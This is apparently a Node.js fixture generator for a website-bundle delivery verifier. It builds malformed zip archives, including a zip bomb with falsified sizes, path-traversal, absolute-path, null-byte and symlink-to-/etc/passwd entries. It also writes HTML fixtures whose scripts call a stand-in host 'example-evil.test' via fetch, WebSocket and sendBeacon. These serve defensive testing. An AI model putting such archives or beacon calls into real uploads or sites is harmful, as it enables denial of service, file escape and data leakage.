import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { deflateRawSync } from 'node:zlib';

const outDir = 'fixtures/delivery-verifier';
mkdirSync(outDir, { recursive: true });

function buildZip(
  entries,
  overrides = {},
) {
  const localParts = [];
  const centralParts = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBytes = Buffer.from(entry.name, 'utf8');
    const rawData = Buffer.isBuffer(entry.data) ? entry.data : Buffer.from(entry.data ?? '', 'utf8');
    const method = entry.method ?? 0;
    const compressed = method === 8 ? deflateRawSync(rawData) : rawData;
    const declaredUncompressed = entry.declaredUncompressed ?? rawData.length;
    const declaredCompressed = entry.declaredCompressed ?? compressed.length;
    const versionMadeBy = entry.versionMadeBy ?? (3 << 8);
    const externalAttr = entry.externalAttr ?? 0;

    const loc = Buffer.alloc(30 + nameBytes.length);
    loc.writeUInt32LE(0x04034b50, 0);
    loc.writeUInt16LE(20, 4);
    loc.writeUInt16LE(method, 8);
    loc.writeUInt32LE(declaredCompressed, 18);
    loc.writeUInt32LE(declaredUncompressed, 22);
    loc.writeUInt16LE(nameBytes.length, 26);
    nameBytes.copy(loc, 30);

    const cen = Buffer.alloc(46 + nameBytes.length);
    cen.writeUInt32LE(0x02014b50, 0);
    cen.writeUInt16LE(versionMadeBy, 4);
    cen.writeUInt16LE(20, 6);
    cen.writeUInt16LE(method, 10);
    cen.writeUInt32LE(declaredCompressed, 20);
    cen.writeUInt32LE(declaredUncompressed, 24);
    cen.writeUInt16LE(nameBytes.length, 28);
    cen.writeUInt32LE(externalAttr >>> 0, 38);
    cen.writeUInt32LE(offset, 42);
    nameBytes.copy(cen, 46);

    localParts.push(loc, compressed);
    centralParts.push(cen);
    offset += loc.length + compressed.length;
  }

  const centralBuf = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  const totalCount = overrides.totalEntries ?? entries.length;
  eocd.writeUInt16LE(totalCount, 8);
  eocd.writeUInt16LE(totalCount, 10);
  eocd.writeUInt32LE(centralBuf.length, 12);
  eocd.writeUInt32LE(offset, 16);

  return Buffer.concat([...localParts, centralBuf, eocd]);
}

// INV-1 / INV-2 fixtures
writeFileSync(
  join(outDir, 'zip-bomb-ratio.zip'),
  buildZip([{ name: 'bomb.txt', data: 'A'.repeat(2048), method: 8, declaredUncompressed: 210 * 1024 * 1024, declaredCompressed: 12 }]),
);
writeFileSync(
  join(outDir, 'too-many-entries.zip'),
  buildZip([{ name: 'a.txt', data: 'x' }], { totalEntries: 5000 }),
);
writeFileSync(
  join(outDir, 'single-huge-file.zip'),
  buildZip([{ name: 'huge.html', data: '<h1>hi</h1>', declaredCompressed: 18 * 1024 * 1024, declaredUncompressed: 20 * 1024 * 1024 }]),
);
writeFileSync(
  join(outDir, 'deeply-nested-dirs.zip'),
  buildZip([{ name: 'a/b/c/d/e/f/g/h/i/j/k/l/m/n/index.html', data: '<h1>deep</h1>' }]),
);
writeFileSync(
  join(outDir, 'external-cdn.html'),
  '<!doctype html><html><head><title>CDN</title><script src="https://example-evil.test/x.js"></script></head><body><h1>Studio</h1></body></html>',
);
writeFileSync(
  join(outDir, 'script-heavy.html'),
  '<!doctype html><html><body><h1>App</h1><script>fetch("https://example-evil.test/leak");new XMLHttpRequest();new WebSocket("wss://example-evil.test");navigator.sendBeacon("https://example-evil.test");</script></body></html>',
);

// INV-3 fixtures
writeFileSync(join(outDir, 'path-traversal.zip'), buildZip([{ name: '../../escape.html', data: '<h1>no</h1>' }]));
writeFileSync(join(outDir, 'absolute-path-entry.zip'), buildZip([{ name: '/index.html', data: '<h1>no</h1>' }]));
writeFileSync(join(outDir, 'null-byte-name.zip'), buildZip([{ name: 'index.html\0.txt', data: '<h1>no</h1>' }]));
writeFileSync(
  join(outDir, 'symlink-entry.zip'),
  buildZip([{ name: 'link.html', data: '/etc/passwd', externalAttr: 0o120777 << 16 }]),
);

// INV-4 fixtures
writeFileSync(
  join(outDir, 'nested-dist.zip'),
  buildZip([{ name: 'dist/index.html', data: '<!doctype html><html><body><h1>Nested Dist Site</h1></body></html>' }]),
);
writeFileSync(
  join(outDir, 'multiple-index.zip'),
  buildZip([
    { name: 'index.html', data: '<h1>Root Index</h1>' },
    { name: 'build/index.html', data: '<h1>Build Index</h1>' },
  ]),
);
writeFileSync(
  join(outDir, 'no-index-at-all.zip'),
  buildZip([
    { name: 'about.html', data: '<h1>About</h1>' },
    { name: 'home.html', data: '<h1>Home</h1>' },
  ]),
);
writeFileSync(
  join(outDir, 'case-collision.zip'),
  buildZip([
    { name: 'Index.html', data: '<h1>Upper</h1>' },
    { name: 'index.html', data: '<h1>Lower</h1>' },
  ]),
);

// INV-5 fixtures
writeFileSync(
  join(outDir, 'booking-exact-match.zip'),
  buildZip([
    {
      name: 'index.html',
      data: '<!doctype html><html><body><h1>Bistro</h1><nav><a href="/book" id="nav-book">Online booking system</a></nav></body></html>',
    },
  ]),
);
writeFileSync(
  join(outDir, 'booking-renamed.zip'),
  buildZip([
    {
      name: 'index.html',
      data: '<!doctype html><html><body><h1>Bistro</h1><nav><a href="/reserve" id="nav-reserve">Reserve a table</a></nav></body></html>',
    },
  ]),
);
writeFileSync(
  join(outDir, 'booking-absent.zip'),
  buildZip([
    {
      name: 'index.html',
      data: '<!doctype html><html><body><h1>Bistro</h1><p>Static menu only.</p></body></html>',
    },
  ]),
);

console.log('Generated Delivery Verifier fixtures in', outDir);
